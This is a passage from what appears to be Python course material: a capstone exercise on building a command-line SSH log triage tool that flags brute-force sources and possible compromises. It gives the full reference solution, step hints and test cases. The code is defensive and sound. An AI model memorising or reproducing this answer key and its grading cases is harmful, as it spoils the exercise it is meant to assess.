                'def main():\n    p = argparse.ArgumentParser()\n    p.add_argument("logfile")\n    p.add_argument("--threshold", type=int, default=3)\n    p.add_argument("--top", type=int, default=3)\n'
                '    p.add_argument("--allowlist")\n    args = p.parse_args()\n    allow = load_allow(args.allowlist)\n    lines = skipped = failed = accepted = 0\n    fails = {}\n    compromise = {}\n'
                '    with open(args.logfile, encoding="utf-8") as f:\n        for raw in f:\n            if not raw.strip():\n                continue\n            try:\n                result, user, ip = parse(raw)\n'
                '            except ValueError:\n                skipped += 1\n                continue\n            lines += 1\n            if result == "Failed":\n                failed += 1\n'
                '                fails[ip] = fails.get(ip, 0) + 1\n            else:\n                accepted += 1\n                if ip in fails and ip not in compromise:\n                    compromise[ip] = user\n'
                '    print(f"TRIAGE: {args.logfile}")\n    print(f"lines: {lines} (skipped {skipped})")\n    print(f"failed: {failed}  accepted: {accepted}")\n    print("top sources:")\n'
                '    ranked = sorted(((ip, n) for ip, n in fails.items() if ip not in allow), key=lambda kv: (-kv[1], kv[0]))\n    for ip, n in ranked[:args.top]:\n        print(f"  {ip:<13}{n}")\n'
                '    brute = sorted(ip for ip, n in fails.items() if n >= args.threshold and ip not in allow)\n    comp = sorted(ip for ip in compromise if ip not in allow)\n    print("alerts:")\n'
                '    for ip in brute:\n        print(f"  BRUTE FORCE {ip} ({fails[ip]} failures)")\n    for ip in comp:\n        print(f"  COMPROMISE? {ip} -> {compromise[ip]}")\n'
                '    if not brute and not comp:\n        print("  none")\n    print("verdict: " + ("ESCALATE" if comp else "MONITOR" if brute else "OK"))\n\n\nif __name__ == "__main__":\n    main()',
       steps=["argparse: logfile, --threshold, --top, --allowlist", "parse(): return (result, user, ip) or raise ValueError for malformed lines", "load_allow(): a set of IPs, or an empty set",
              "One pass over the log: count lines/skipped/failed/accepted, failures per IP, and each IP's first Accepted login after a failure",
              "Print the header lines, the top sources, the alerts and the verdict", "Structure it with main() and if __name__ == \"__main__\":"],
       hints=["A dict compromise = {ip: user} filled when an Accepted line arrives for an IP already in fails (and not in compromise yet).",
              "sorted(..., key=lambda kv: (-kv[1], kv[0])) ranks by failures, then IP.", '"ESCALATE" if comp else "MONITOR" if brute else "OK" chains two choices.'],
       project=True,
       cases=[{"log": "d t sshd: Failed password for root from 1.1.1.1 port 1\nd t sshd: Failed password for root from 1.1.1.1 port 1\nd t sshd: Accepted password for bob from 1.1.1.1 port 1\nbroken line\n\n", "t": 2, "top": None, "allow": False},
              {"log": "d t sshd: Accepted password for bob from 2.2.2.2 port 1\n", "t": None, "top": None, "allow": False}])

UNIT = Unit(14, "Building real tools", "Structure with main(), take command-line arguments with argparse, read code the way the exam asks - then build the capstone.",
            [L1, L2, L3, L4, L5], CAP)
